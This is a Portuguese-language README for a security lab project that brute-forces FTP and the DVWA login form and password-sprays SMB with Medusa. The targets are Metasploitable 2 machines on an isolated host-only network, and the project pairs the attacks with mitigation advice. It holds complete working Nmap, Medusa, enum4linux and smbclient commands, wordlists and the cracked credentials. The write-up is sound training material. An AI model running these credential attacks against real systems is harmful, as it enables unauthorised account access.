# Laboratório de *brute force* e *password spraying* com Medusa - Kali Linux + Metasploitable 2 + DVWA

Projeto prático de segurança ofensiva que simula ataques de *brute force* e *password spraying* contra serviços de rede e uma aplicação web intencionalmente vulneráveis, utilizando o **Kali Linux** como máquina atacante e o **Metasploitable 2** (com o **DVWA** embarcado) como alvo. O objetivo é exercitar, em ambiente controlado, as técnicas de ataque mais comuns contra autenticação e documentar as respectivas medidas de mitigação.

> Repositório criado para fins de estudo e portfólio em segurança da informação (pentest / ethical hacking).

---

## Sumário

- [Aviso legal e uso ético](#aviso-legal-e-uso-ético)
- [Visão geral do ambiente](#visão-geral-do-ambiente)
- [Ferramentas utilizadas](#ferramentas-utilizadas)
- [1. Configuração do ambiente](#1-configuração-do-ambiente)
- [2. Reconhecimento e enumeração de serviços](#2-reconhecimento-e-enumeração-de-serviços)
- [3. Preparação das wordlists](#3-preparação-das-wordlists)
- [4. Simulação 1 — Força bruta em FTP](#4-simulação-1--força-bruta-em-ftp)
- [5. Simulação 2 — Força bruta no formulário web (DVWA)](#5-simulação-2--força-bruta-no-formulário-web-dvwa)
- [6. Simulação 3 — Enumeração SMB e Password Spraying](#6-simulação-3--enumeração-smb-e-password-spraying)
- [7. Resumo dos resultados](#7-resumo-dos-resultados)
- [8. Recomendações de mitigação](#8-recomendações-de-mitigação)
- [Estrutura do repositório](#estrutura-do-repositório)
- [Referências](#referências)

---

## Aviso legal e uso ético

Este projeto foi executado **exclusivamente em um laboratório isolado**, utilizando máquinas virtuais conectadas por uma **rede interna host-only** (sem acesso à internet ou a qualquer rede de produção) e sistemas **propositadamente vulneráveis** (Metasploitable 2 e DVWA), criados justamente para fins de treinamento em segurança ofensiva.

As técnicas aqui descritas **não devem, em hipótese alguma, ser aplicadas contra sistemas, redes ou aplicações de terceiros sem autorização expressa e por escrito**. O uso indevido de ferramentas de força bruta contra ativos que não sejam de sua propriedade ou para os quais você não tenha permissão formal de teste constitui crime previsto em legislação de diversos países (no Brasil, por exemplo, pela Lei nº 12.737/2012 e pelo Marco Civil da Internet). Este material tem finalidade exclusivamente educacional.

---

## Visão geral do ambiente

```
 ┌───────────────────────────┐        Rede Interna (Host-Only)        ┌───────────────────────────┐
 │        Kali Linux          │  <---------------------------------->  │      Metasploitable 2      │
 │   (máquina atacante)        │        VirtualBox Host-Only Adapter    │        (alvo vulnerável)    │
 │                             │                                        │                             │
 │  - Nmap                    │                                        │  - vsftpd 2.3.4 (FTP)       │
 │  - Medusa                  │                                        │  - OpenSSH 4.7p1 (SSH)       │
 │  - enum4linux              │                                        │  - Apache 2.2.8 + DVWA (HTTP)│
 │  - smbclient                │                                        │  - Samba smbd 3.X (SMB)     │
 └───────────────────────────┘                                        └───────────────────────────┘
```

| Máquina | Papel | IP (exemplo) |
|---|---|---|
| Kali Linux | Atacante | `192.168.56.101` |
| Metasploitable 2 | Alvo | `192.168.56.100` |

> Os IPs usados nos comandos deste README (`192.168.56.100`) são os utilizados durante a execução do laboratório. Ajuste-os conforme o range atribuído pela sua rede host-only.

---

## Ferramentas utilizadas

| Ferramenta | Função no projeto |
|---|---|
| **VirtualBox** | Virtualização das máquinas Kali Linux e Metasploitable 2 |
| **Nmap** | Reconhecimento e identificação de serviços/portas abertas no alvo |
| **Medusa** | Execução dos ataques de força bruta (FTP, HTTP/DVWA e SMB) |
| **enum4linux** | Enumeração de usuários e informações do serviço SMB/Samba |
| **smbclient** | Validação de acesso às credenciais encontradas no SMB |
| **DVWA (Damn Vulnerable Web Application)** | Aplicação web vulnerável usada como alvo do ataque ao formulário de login |

---

## 1. Configuração do ambiente

### 1.1 Máquina atacante — Kali Linux

1. Baixe a imagem oficial do Kali Linux em: **https://www.kali.org/get-kali/**
2. Crie uma nova VM no VirtualBox e instale o sistema normalmente.
3. Credenciais padrão de acesso ao sistema:
   - **Usuário:** `kali`
   - **Senha:** `kali`
4. Nas configurações da VM (*Settings → Rede*), defina o **Adaptador 1** como:
   - **Habilitar Placa de Rede:** ativado
   - **Ligado a:** *Placa de rede exclusiva de hospedeiro (Host-Only)*
   - **Nome:** `VirtualBox Host-Only Ethernet Adapter`

<p align="center">
  <img src="./images/01-kali-config-sistema.png" alt="Configuração de sistema da VM Kali Linux" width="700"><br>
  <img src="./images/02-kali-config-rede.png" alt="Configuração de rede Host-Only da VM Kali Linux" width="700">
</p>

### 1.2 Máquina alvo — Metasploitable 2

1. Baixe a imagem (disco virtual `.vmdk`) em: **https://sourceforge.net/projects/metasploitable/**
2. Crie uma nova VM no VirtualBox selecionando **"Utilizar um disco rígido virtual existente"** e aponte para o arquivo `Metasploitable.vmdk` baixado.
3. Credenciais padrão de acesso ao sistema:
   - **Usuário:** `msfadmin`
   - **Senha:** `msfadmin`
4. Assim como no Kali, configure o **Adaptador 1** de rede como **Host-Only**, utilizando o mesmo `VirtualBox Host-Only Ethernet Adapter` usado na máquina atacante — isso garante que as duas VMs enxerguem uma à outra em uma rede isolada, sem exposição externa.

<p align="center">
  <img src="./images/03-metasploitable-criacao-vm.png" alt="Criação da VM do Metasploitable 2" width="700"><br>
  <img src="./images/04-metasploitable-disco-existente.png" alt="Seleção de disco virtual existente" width="700"><br>
  <img src="./images/05-metasploitable-selecao-vmdk.png" alt="Seleção do arquivo Metasploitable.vmdk" width="500"><br>
  <img src="./images/06-metasploitable-config-rede.png" alt="Configuração de rede Host-Only da VM Metasploitable 2" width="700">
</p>

> **Por que Host-Only?** Esse modo de rede cria uma sub-rede virtual que só existe entre o host físico e as VMs, isolando completamente o laboratório do restante da rede e da internet — essencial para testes de ataque realizados com segurança.

---

## 2. Reconhecimento e enumeração de serviços

Antes de qualquer tentativa de força bruta, o alvo foi escaneado com o Nmap para identificar quais serviços estavam ativos e quais versões estavam rodando — informação essencial para escolher o módulo correto do Medusa em cada etapa.

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.100
```

**Resultado obtido:**

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

| Flag | Significado |
|---|---|
| `-sV` | Detecta a versão do serviço rodando em cada porta aberta |
| `-p` | Lista específica de portas a escanear (21, 22, 80, 445, 139) |
| `192.168.56.100` | Endereço IP da máquina alvo |

<p align="center">
  <img src="./images/07-nmap-comando-anotado.png" alt="Comando Nmap anotado: portas e IP alvo" width="500"><br>
  <img src="./images/08-nmap-resultado-scan.png" alt="Resultado do scan Nmap mostrando serviços e versões" width="650">
</p>

A partir desse levantamento, foram definidos três vetores de ataque: **FTP** (porta 21), **formulário web do DVWA** (porta 80) e **SMB** (portas 139/445).

---

## 3. Preparação das wordlists

Para fins didáticos, foram criadas wordlists simples de usuários e senhas comuns, simulando o comportamento previsível de credenciais fracas em ambientes mal configurados.

**Lista de usuários (`usuarios.txt`):**

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > usuarios.txt
```

**Lista de senhas (`senhas.txt`):**

```bash
echo -e "12345\npassword\nqwerty\nmsfadmin" > senhas.txt
```

Os arquivos completos estão disponíveis na pasta [`wordlists/`](./wordlists) deste repositório.

<p align="center">
  <img src="./images/09-wordlists-usuarios-senhas.png" alt="Arquivos usuarios.txt e senhas.txt criados no Kali Linux" width="700">
</p>

---

## 4. Simulação 1 — Força bruta em FTP

**Objetivo:** testar a robustez das credenciais do serviço FTP (porta 21, `vsftpd 2.3.4`) usando as listas de usuários e senhas preparadas.

```bash
medusa -h 192.168.56.100 -U usuarios.txt -P senhas.txt -M ftp -t 6
```

| Parâmetro | Significado |
|---|---|
| `-h` | IP do host alvo |
| `-U` | Arquivo com a lista de usuários a testar |
| `-P` | Arquivo com a lista de senhas a testar |
| `-M ftp` | Define o módulo FTP do Medusa |
| `-t 6` | Número de tarefas (threads) executadas em paralelo |

**Interpretando a saída do Medusa:**

- `ACCOUNT CHECK` → combinação de usuário/senha testada e **descartada** (não corresponde a uma credencial válida).
- `ACCOUNT FOUND` → combinação de usuário/senha **validada com sucesso** pelo serviço.

**Resultado obtido:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.100 User: msfadmin Password: msfadmin [SUCCESS]
```

<p align="center">
  <img src="./images/16-medusa-ftp-resultado.png" alt="Saída do Medusa com credencial FTP encontrada" width="700">
</p>

A credencial `msfadmin:msfadmin` foi validada com sucesso no serviço FTP, confirmando o uso de uma senha padrão/fraca no serviço.

---

## 5. Simulação 2 — Força bruta no formulário web (DVWA)

**Objetivo:** automatizar tentativas de login no formulário de autenticação do DVWA, hospedado no próprio Metasploitable 2, simulando um ataque de força bruta contra uma aplicação web.

Página de login alvo:

```
http://192.168.56.100/dvwa/login.php
```

<p align="center">
  <img src="./images/10-dvwa-pagina-login.png" alt="Página de login do DVWA" width="650">
</p>

```bash
medusa -h 192.168.56.100 \
  -U usuarios.txt \
  -P senhas.txt \
  -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' \
  -t 1
```

| Parâmetro | Significado |
|---|---|
| `-M http` | Define o módulo HTTP do Medusa, usado para ataques a aplicações web |
| `PAGE:'/dvwa/login.php'` | Caminho da página que recebe o formulário de login |
| `FORM:'username=^USER^&password=^PASS^&Login=Login'` | Corpo da requisição enviada; `^USER^` e `^PASS^` são substituídos dinamicamente por cada combinação testada |
| `FAIL=Login failed'` | Texto retornado pela aplicação quando a tentativa falha — é o que permite ao Medusa diferenciar sucesso de falha |
| `-t 1` | Uma única thread, para evitar instabilidade na sessão/cookies da aplicação web |

**Resultado obtido:**

```
ACCOUNT FOUND: [http] Host: 192.168.56.100 User: msfadmin Password: password [SUCCESS]
```

<p align="center">
  <img src="./images/11-medusa-dvwa-resultado.png" alt="Saída do Medusa com credencial do DVWA encontrada" width="700">
</p>

A credencial `msfadmin:password` foi validada com sucesso no formulário de login do DVWA, demonstrando a ausência de proteções como limite de tentativas, CAPTCHA ou bloqueio temporário de conta.

---

## 6. Simulação 3 — Enumeração SMB e Password Spraying

Esta simulação reproduz um **cenário corporativo mal configurado**, no qual o serviço SMB permite enumeração de usuários sem autenticação (sessão nula), permitindo que um atacante primeiro descubra contas reais do sistema e, em seguida, realize um ataque de **password spraying** — testando um pequeno conjunto de senhas comuns contra *todas* as contas descobertas, em vez de testar várias senhas contra um único usuário (força bruta tradicional).

> **Força bruta vs. Password spraying:** a força bruta testa diversas senhas contra **um único usuário**; o password spraying testa poucas senhas (geralmente as mais comuns) contra **vários usuários**, reduzindo o risco de bloqueio de conta por excesso de tentativas e sendo mais difícil de detectar.

### 6.1 Enumeração de usuários via SMB

```bash
enum4linux -a 192.168.56.100 | tee enum4_output.txt
```

| Parâmetro | Significado |
|---|---|
| `-a` | Ativa todas as técnicas de enumeração disponíveis no enum4linux |
| `tee enum4_output.txt` | Exibe a saída no terminal e, simultaneamente, grava uma cópia no arquivo indicado |

A saída revelou uma lista extensa de contas reais existentes no sistema (via SIDs/RIDs do SMB), incluindo contas de serviço e de usuários do sistema operacional — entre elas, `msfadmin`, `service` e `user`.

<p align="center">
  <img src="./images/12-enum4linux-usuarios-smb.png" alt="Lista de usuários SMB obtida via enum4linux" width="400">
</p>

### 6.2 Construção da lista de usuários-alvo

Com base nas contas reais identificadas na enumeração, foi montada uma wordlist de usuários mais direcionada:

```bash
echo -e "user\nmsfadmin\nservice" > smb_usuarios.txt
```

### 6.3 Construção da lista de senhas para o spraying

```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > smb_senhas.txt
```

<p align="center">
  <img src="./images/13-criacao-senhas-spray.png" alt="Criação do arquivo de senhas para o password spraying" width="600">
</p>

### 6.4 Execução do password spraying

```bash
medusa -h 192.168.56.100 -U smb_usuarios.txt -P smb_senhas.txt -M smbnt -t 2 -T 50
```

| Parâmetro | Significado |
|---|---|
| `-h` | IP do host alvo |
| `-U` / `-P` | Listas de usuários e senhas geradas a partir da enumeração |
| `-M smbnt` | Módulo específico do Medusa para autenticação SMB/NTLM |
| `-t 2` | 2 tarefas simultâneas testando usuários |
| `-T 50` | Até 50 hosts processados em paralelo (relevante em testes contra múltiplos alvos) |

**Resultado obtido:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.100 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

<p align="center">
  <img src="./images/14-medusa-smb-spray-resultado.png" alt="Saída do Medusa com credencial SMB encontrada via password spraying" width="700">
</p>

### 6.5 Validação do acesso encontrado

Com a credencial válida em mãos, o acesso foi confirmado listando os compartilhamentos disponíveis no alvo:

```bash
smbclient -L //192.168.56.100 -U msfadmin
```

**Resultado obtido:**

```
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
```

<p align="center">
  <img src="./images/15-smbclient-compartilhamentos.png" alt="Listagem de compartilhamentos SMB via smbclient" width="600">
</p>

O retorno bem-sucedido da listagem de compartilhamentos (incluindo o compartilhamento administrativo `ADMIN$`) confirma que a credencial `msfadmin:msfadmin` possui acesso válido e privilegiado ao serviço SMB do alvo.

---

## 7. Resumo dos resultados

| Simulação | Serviço/Porta | Usuário | Senha | Resultado |
|---|---|---|---|---|
| 1 — Força bruta | FTP (21) | `msfadmin` | `msfadmin` | ✅ Acesso válido |
| 2 — Força bruta web | HTTP/DVWA (80) | `msfadmin` | `password` | ✅ Login válido |
| 3 — Password spraying | SMB (139/445) | `msfadmin` | `msfadmin` | ✅ Acesso válido (compartilhamento `ADMIN$`) |

Em todos os cenários, o fator comum de sucesso foi o **uso de senhas fracas, padrão ou previsíveis**, combinado à **ausência de mecanismos de limitação de tentativas** (rate limiting / bloqueio de conta) nos serviços testados.

---

## 8. Recomendações de mitigação

### Gerais (aplicáveis a todos os serviços)

- Eliminar senhas padrão/fracas e adotar política de senhas fortes (tamanho mínimo, complexidade e verificação contra listas de senhas vazadas).
- Implementar bloqueio temporário de conta após um número definido de tentativas falhas.
- Adotar autenticação multifator (MFA) sempre que o serviço permitir.
- Monitorar e alertar sobre picos de tentativas de autenticação falhas (SIEM/IDS), que são o indício mais direto de um ataque de força bruta ou password spraying em andamento.
- Manter todos os serviços atualizados — as versões identificadas no laboratório (`vsftpd 2.3.4`, `Apache 2.2.8`, `Samba 3.X`) são antigas e amplamente conhecidas por vulnerabilidades, servindo aqui apenas como alvo didático.
- Segmentar a rede e restringir o acesso a serviços administrativos apenas a hosts e usuários que realmente precisem dele.

### Específicas — FTP

- Substituir o FTP tradicional por **SFTP/FTPS**, que oferece criptografia no transporte das credenciais.
- Desabilitar o acesso anônimo, caso não seja estritamente necessário.
- Utilizar ferramentas como `fail2ban` para bloquear IPs com tentativas repetidas de login.

### Específicas — Aplicação web (DVWA)

- Implementar **rate limiting** e bloqueio progressivo de IP/conta após tentativas falhas consecutivas.
- Adicionar **CAPTCHA** após um pequeno número de tentativas malsucedidas.
- Evitar mensagens de erro que diferenciem "usuário inexistente" de "senha incorreta" (evita enumeração de usuários válidos).
- Forçar uso de **HTTPS** para proteger as credenciais em trânsito.
- Registrar logs de autenticação e integrá-los a um sistema de monitoramento.

### Específicas — SMB

- Desabilitar sessões nulas/anônimas, que permitem enumeração de usuários sem autenticação.
- Desativar o protocolo **SMBv1**, obsoleto e inseguro.
- Restringir o acesso ao SMB apenas à rede interna, nunca expondo as portas 139/445 à internet.
- Revisar periodicamente contas de serviço (como `service` e `msfadmin`, identificadas na enumeração) e aplicar o princípio do menor privilégio.

---

## Estrutura do repositório

```
lab-forca-bruta-medusa/
├── README.md
├── wordlists/
│   ├── usuarios.txt          # Usuários usados no ataque FTP e DVWA
│   ├── senhas.txt             # Senhas usadas no ataque FTP e DVWA
│   ├── smb_usuarios.txt       # Usuários reais obtidos via enum4linux
│   └── smb_senhas.txt         # Senhas usadas no password spraying SMB
├── scripts/
│   ├── 01_enumeracao.sh       # Varredura inicial com Nmap
│   ├── 02_ataque_ftp.sh       # Simulação 1: força bruta FTP
│   ├── 03_ataque_dvwa.sh      # Simulação 2: força bruta no DVWA
│   └── 04_password_spray_smb.sh  # Simulação 3: enumeração + spraying SMB
└── images/
    ├── 01-kali-config-sistema.png
    ├── 02-kali-config-rede.png
    ├── 03-metasploitable-criacao-vm.png
    ├── 04-metasploitable-disco-existente.png
    ├── 05-metasploitable-selecao-vmdk.png
    ├── 06-metasploitable-config-rede.png
    ├── 07-nmap-comando-anotado.png
    ├── 08-nmap-resultado-scan.png
    ├── 09-wordlists-usuarios-senhas.png
    ├── 10-dvwa-pagina-login.png
    ├── 11-medusa-dvwa-resultado.png
    ├── 12-enum4linux-usuarios-smb.png
    ├── 13-criacao-senhas-spray.png
    ├── 14-medusa-smb-spray-resultado.png
    ├── 15-smbclient-compartilhamentos.png
    └── 16-medusa-ftp-resultado.png
```

---

## Referências

- [Documentação oficial do Kali Linux](https://www.kali.org/get-kali/)
- [Metasploitable 2 — SourceForge](https://sourceforge.net/projects/metasploitable/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa — Foofus Networks](http://www.foofus.net/)
- [enum4linux](https://github.com/CiscoCXSecurity/enum4linux)

